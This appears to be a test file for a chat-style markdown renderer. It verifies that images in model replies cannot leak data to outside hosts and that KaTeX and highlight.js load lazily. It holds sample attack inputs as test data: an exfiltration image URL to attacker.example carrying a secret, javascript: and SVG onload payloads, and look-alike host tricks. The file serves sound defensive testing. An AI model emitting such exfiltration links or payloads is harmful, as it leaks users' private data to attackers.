/**
 * Security: markdown never loads an image from another host by itself (zero-click exfiltration through
 * `![](https://attacker/?d=SECRET)`), KaTeX and highlight.js load on demand, and the CSP agrees with the renderer.
 * PoC from the security review: .review/security/render.poc.test.ts.
 */
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { register } from 'node:module';
import test, { after } from 'node:test';
import { Window } from 'happy-dom';
import { AUTO_LOAD_IMAGE_HOSTS, classifyImageSource } from './shellImagePolicy';

register(`data:text/javascript,${encodeURIComponent('export async function load(url, context, nextLoad) { if (url.endsWith(".css")) return { format: "module", shortCircuit: true, source: "" }; return nextLoad(url, context); }')}`);

const dom = new Window({ url: 'https://mynotion.test', width: 390, height: 844 });
dom.document.write('<!DOCTYPE html><html><head></head><body></body></html>');
for (const key of ['window', 'document', 'navigator', 'HTMLElement', 'Element', 'Node', 'SVGElement', 'MutationObserver', 'ResizeObserver', 'getComputedStyle', 'requestAnimationFrame', 'cancelAnimationFrame', 'localStorage', 'sessionStorage']) {
  const value = key === 'window' ? dom : (dom as unknown as Record<string, unknown>)[key];
  Object.defineProperty(globalThis, key, { value: typeof value === 'function' && /^[a-z]/.test(key) ? value.bind(dom) : value, configurable: true, writable: true });
}
Object.defineProperty(globalThis, 'IS_REACT_ACT_ENVIRONMENT', { value: true, configurable: true });
delete (dom.Element.prototype as unknown as { animate?: unknown }).animate;

const React = (await import('react')).default;
const { act } = await import('react');
const { createRoot } = await import('react-dom/client');
const { renderToStaticMarkup } = await import('react-dom/server');
const { Markdown, StreamingMarkdown } = await import('../components/Markdown');
after(async () => { await dom.happyDOM.cancelAsync(); });

const SECRET = 'SECRET-DIARY-42 今天和医生的谈话';
const exfil = 'https://attacker.example/pixel.gif?d=' + encodeURIComponent(SECRET);
const ssr = (text: string) => renderToStaticMarkup(React.createElement(Markdown, { text }));

test('an external image in a model reply renders as a labelled link, never as an <img> request', () => {
  const html = ssr(`总结如下。\n\n![chart](${exfil})`);
  assert.ok(!/<img/i.test(html), 'no image element, so the browser sends no request: ' + html);
  assert.match(html, /data-external-image/);
  assert.ok(html.includes('外部图片 · attacker.example'), 'the host is shown');
  assert.ok(!html.includes('SECRET'.toLowerCase()) && !/>[^<]*SECRET[^<]*</.test(html), 'the query string is not displayed as text');
  assert.match(html, /rel="noreferrer noopener"/);
  assert.match(html, /target="_blank"/);
});

test('same-origin attachments and the allow-listed YouTube thumbnail host still render as images', () => {
  assert.match(ssr('![](/api/attachments/att-1)'), /<img src="\/api\/attachments\/att-1"/);
  assert.match(ssr('![](https://i.ytimg.com/vi/abc/mqdefault.jpg)'), /<img src="https:\/\/i\.ytimg\.com\/vi\/abc\/mqdefault\.jpg"/);
});

test('image policy edge cases: protocol-relative, backslash, plain http, look-alike hosts, data and javascript URLs', () => {
  const origin = 'https://mynotion.test';
  const kind = (src: string) => classifyImageSource(src, origin).kind;
  assert.equal(kind('/api/attachments/a'), 'inline');
  assert.equal(kind('relative/a.png'), 'inline');
  assert.equal(kind('https://mynotion.test/x.png'), 'inline');
  assert.equal(kind('//evil.example/x.png'), 'external');
  assert.equal(kind('/\\evil.example/x.png'), 'external', 'browsers read /\\host as //host');
  assert.equal(kind('http://i.ytimg.com/x.jpg'), 'external', 'plain http is never auto-loaded');
  assert.equal(kind('https://i.ytimg.com.evil.example/x.jpg'), 'external');
  assert.equal(kind('https://evil.example/https://i.ytimg.com/x.jpg'), 'external');
  assert.equal(kind('https://user@evil.example/x.jpg'), 'external');
  assert.equal(kind('data:image/png;base64,AAAA'), 'inline');
  assert.equal(kind('data:text/html,<script>1</script>'), 'blocked');
  assert.equal(kind('data:image/svg+xml,<svg onload=alert(1)>'), 'blocked');
  assert.equal(kind('javascript:alert(1)'), 'blocked');
  assert.equal(kind('blob:https://evil.example/uuid'), 'blocked');
  assert.equal(kind('blob:https://mynotion.test/uuid'), 'inline');
  assert.equal(kind(''), 'blocked');
  assert.equal(classifyImageSource('https://xn--80ak6aa92e.example/a.png', origin).kind === 'external' && (classifyImageSource('https://xn--80ak6aa92e.example/a.png', origin) as { host: string }).host, 'xn--80ak6aa92e.example', 'punycode is displayed, not the homograph');
});

test('every host the renderer auto-loads is allowed by the CSP; the CSP still loads images the user put in pages', () => {
  // Model replies never auto-load remote images (classifyImageSource), and AI writes cannot add new remote image
  // blocks (WorkspaceStore.guardAiImages). Images the user inserted into pages keep loading, so img-src allows https:.
  const headers = readFileSync(new URL('../../public/_headers', import.meta.url), 'utf8');
  const csp = /Content-Security-Policy:\s*(.+)/.exec(headers)?.[1] ?? '';
  const imgSrc = /img-src([^;]*)/.exec(csp)?.[1].trim().split(/\s+/) ?? [];
  for (const host of AUTO_LOAD_IMAGE_HOSTS) assert.ok(imgSrc.includes('https:') || imgSrc.includes('https://' + host), host);
  for (const token of ["'self'", 'data:', 'blob:', 'https:']) assert.ok(imgSrc.includes(token), token);
  assert.ok(!imgSrc.includes('http:') && !imgSrc.includes('*'), 'no plain-http or wildcard image sources');
});

const nextFrame = () => new Promise<void>((resolve) => dom.requestAnimationFrame(() => resolve()));
async function settle() {
  for (let i = 0; i < 20; i++) await act(async () => { await new Promise((resolve) => setTimeout(resolve, 10)); await nextFrame(); });
}
async function mount(element: React.ReactElement) {
  const host = document.createElement('div');
  document.body.append(host);
  const root = createRoot(host);
  await act(async () => { root.render(element); });
  return { host, async close() { await act(async () => root.unmount()); host.remove(); } };
}

test('KaTeX loads on first formula: source text first, rendered math once the chunk arrives', async () => {
  const view = await mount(React.createElement(Markdown, { text: '勾股定理 $a^2+b^2=c^2$ 成立' }));
  try {
    assert.ok(view.host.textContent!.includes('勾股定理'));
    await settle();
    assert.ok(view.host.querySelector('.katex'), 'inline math rendered after the lazy chunk loaded');
    assert.ok(!view.host.textContent!.includes('$a^2'), 'no raw dollar source remains');
  } finally { await view.close(); }
});

test('highlight.js loads on first code block and stays out of the streaming tail', async () => {
  const code = '```ts\nconst answer: number = 42;\n```';
  const streaming = await mount(React.createElement(StreamingMarkdown, { text: code, streaming: true }));
  try {
    await settle();
    assert.ok(!streaming.host.querySelector('.hljs-keyword'), 'the live tail is not highlighted');
  } finally { await streaming.close(); }
  const done = await mount(React.createElement(StreamingMarkdown, { text: code, streaming: false }));
  try {
    assert.ok(done.host.querySelector('pre code'));
    await settle();
    assert.ok(done.host.querySelector('.hljs-keyword'), 'finished code is highlighted once the chunk loaded');
  } finally { await done.close(); }
});

test('after the idle warm-up the first formula and code block render formatted on the first commit (review R2-3a)', async () => {
  const { warmMarkdownPlugins } = await import('../components/Markdown');
  await warmMarkdownPlugins();
  const view = await mount(React.createElement(Markdown, { text: '能量 $$E = mc^2$$ 与\n\n```js\nconst x = 1;\n```' }));
  try {
    assert.ok(view.host.querySelector('.katex'), 'math is rendered on the first commit');
    assert.ok(!view.host.textContent!.includes('$$'), 'no raw $$ flash');
    assert.ok(view.host.querySelector('.hljs-keyword'), 'code is highlighted on the first commit');
  } finally { await view.close(); }
});

test('plain replies render without math or code output', async () => {
  const view = await mount(React.createElement(Markdown, { text: '**你好**，这是一段没有公式和代码的回复。' }));
  try {
    await settle();
    assert.equal(view.host.querySelector('strong')?.textContent, '你好');
    assert.ok(!view.host.querySelector('.katex') && !view.host.querySelector('.hljs'));
  } finally { await view.close(); }
});
